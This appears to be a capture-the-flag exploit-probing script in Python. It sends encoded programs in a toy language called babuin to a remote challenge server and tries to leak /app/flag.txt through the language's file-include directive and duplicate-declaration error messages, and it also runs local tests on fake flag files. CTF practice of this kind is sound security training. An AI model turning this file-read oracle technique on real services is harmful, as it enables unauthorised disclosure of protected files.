#!/usr/bin/env python3
"""
Approach 01 — Forage Oracle
Tests duplicate declaration leak via forage.
"""
import base64
import socket
import time
import os
import subprocess
import tempfile

REMOTE = ("tcp.sasc.tf", 31337)
TIMEOUT = 4

def send_program(code: str) -> str:
    b64 = base64.b64encode(code.encode()).decode()
    try:
        s = socket.create_connection(REMOTE, timeout=5)
        s.settimeout(3)
        s.sendall((b64 + "\n").encode())
        time.sleep(0.9)
        data = b""
        s.settimeout(1.2)
        try:
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
                if len(data) > 8192:
                    break
        except socket.timeout:
            pass
        s.close()
        return data.decode(errors="ignore")
    except Exception as e:
        return f"ERROR {e}"

def local_test_fake():
    # Create fake flag file that is valid babuin with jungle sasc
    fake_path = "/tmp/fake_flag.txt"
    with open(fake_path, "w") as f:
        f.write("jungle sasc\n\tfield1\n\n")
    # Program declares same jungle then forages
    code = f'forage "{fake_path}"\njungle sasc\n\tfield2\n\nbabuin main()\n\toutput("hi")\n\thoard 0\n'
    open("/tmp/a.bbn","w").write(code)
    r = subprocess.run(["/home/kaizo/kapersky/pwn/babuin/babuin","/tmp/a.bbn"], capture_output=True, text=True, timeout=2)
    print("LOCAL duplicate jungle sasc test:")
    print("STDOUT:", r.stdout[:500])
    print("STDERR:", r.stderr[:500])
    print("RC:", r.returncode)
    # Test duplicate function
    with open(fake_path, "w") as f:
        f.write('babuin sasc()\n\toutput("evil")\n\thoard 0\n')
    code2 = f'forage "{fake_path}"\nbabuin sasc()\n\toutput("hi")\n\thoard 0\n\nbabuin main()\n\toutput("hi2")\n\thoard 0\n'
    open("/tmp/a.bbn","w").write(code2)
    r2 = subprocess.run(["/home/kaizo/kapersky/pwn/babuin/babuin","/tmp/a.bbn"], capture_output=True, text=True, timeout=2)
    print("\nLOCAL duplicate function sasc test:")
    print("STDOUT:", r2.stdout[:500])
    print("STDERR:", r2.stderr[:500])
    print("RC:", r2.returncode)
    # Test generic flag-like content
    with open(fake_path, "w") as f:
        f.write("sasc{FAKEFLAG}\n")
    code3 = f'forage "{fake_path}"\nbabuin main()\n\toutput("hi")\n\thoard 0\n'
    open("/tmp/a.bbn","w").write(code3)
    r3 = subprocess.run(["/home/kaizo/kapersky/pwn/babuin/babuin","/tmp/a.bbn"], capture_output=True, text=True, timeout=2)
    print("\nLOCAL generic flag-like (sasc{) test:")
    print("STDOUT:", r3.stdout[:500])
    print("STDERR:", r3.stderr[:500])
    print("RC:", r3.returncode)

if __name__ == "__main__":
    print("=== LOCAL TESTS ===")
    local_test_fake()
    print("\n=== REMOTE PROBES ===")
    candidates = ["sasc", "flag", "SASC", "FLAG", "a", "b", "test", "sasc{", "babuin", "jungle"]
    for cand in candidates:
        # jungle candidate
        code_j = f'jungle {cand}\n\tfield1\n\nforage "/app/flag.txt"\nbabuin main()\n\toutput("hi")\n\thoard 0\n' if cand.isidentifier() else None
        if code_j:
            resp = send_program(code_j)
            print(f"jungle {cand!r} => {resp[:200]!r}")
            time.sleep(0.3)
        # babuin candidate
        if cand.isidentifier():
            code_b = f'babuin {cand}()\n\toutput("hi")\n\thoard 0\n\nforage "/app/flag.txt"\nbabuin main()\n\toutput("hi2")\n\thoard 0\n'
            resp2 = send_program(code_b)
            print(f"babuin {cand!r} => {resp2[:200]!r}")
            time.sleep(0.3)

    # also test direct forage without dummy
    resp0 = send_program('forage "/app/flag.txt"\nbabuin main()\n\toutput("hi")\n\thoard 0\n')
    print(f"\ndirect forage => {resp0[:300]!r}")

    # test forage interpolation failure
    resp_i = send_program('forage "/app/${flag}"\nbabuin main()\n\toutput("hi")\n\thoard 0\n')
    print(f"interpolation => {resp_i[:300]!r}")

    # test failed open vs parse error to confirm oracle
    resp_nonexist = send_program('forage "/nonexistent_xyz"\nbabuin main()\n\toutput("hi")\n\thoard 0\n')
    print(f"nonexistent => {resp_nonexist[:300]!r}")

    print("\nDone")
